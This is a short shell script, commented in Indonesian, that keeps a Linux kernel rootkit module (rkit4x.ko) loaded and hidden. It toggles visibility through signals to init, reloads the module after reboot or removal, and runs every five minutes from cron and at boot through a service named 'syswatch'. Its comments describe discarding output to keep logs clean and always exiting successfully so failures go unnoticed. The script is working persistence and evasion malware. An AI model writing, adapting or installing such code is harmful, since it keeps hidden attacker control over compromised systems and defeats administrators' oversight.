#!/bin/sh
# rkit-ensure.sh — WATCHER: pastikan rootkit terpasang & tersembunyi.
#   1. tampilkan dulu bila tersembunyi (kill -s 62 -> terbaca di /proc/modules)
#   2. bila hilang (reboot / rmmod) -> muat ulang; daftar hide dari
#      /var/lib/rkit/state dibaca rkit-load.sh (sumber kebenaran)
#   3. Sembunyikan lagi (kill -s 64) -> lsmod kosong
#
# Dipakai 2 jalur (isi identik, tanpa output -> jurnal bersih):
#   - cron      : */5 * * * * /usr/local/bin/rehide.sh
#   - boot      : syswatch.service (ExecStart=/usr/local/bin/rehide.sh)
#
# Di mesin dipasang sebagai /usr/local/bin/rehide.sh (path terlindungi
# protect_418 — non-owner tak bisa ubah/hapus walau root).
# Selalu exit 0 supaya unit tak pernah masuk state failed.
set -u
KO=${1:-/.rtkit/rkit4x.ko}
LOAD=${2:-/.rtkit/tools/rkit-load.sh}

# 1. modul tersembunyi -> tampilkan dulu (tanpa modul: sinyal diabaikan init)
kill -s 62 1 2>/dev/null

# 2. hilang -> muat ulang (rkit-load.sh gagal diam-diam = tak mengganggu)
if ! grep -q '^rkit4x ' /proc/modules 2>/dev/null; then
	sh "$LOAD" "$KO" legacy >/dev/null 2>&1
fi

# 3. sembunyikan lagi
kill -s 64 1 2>/dev/null
exit 0
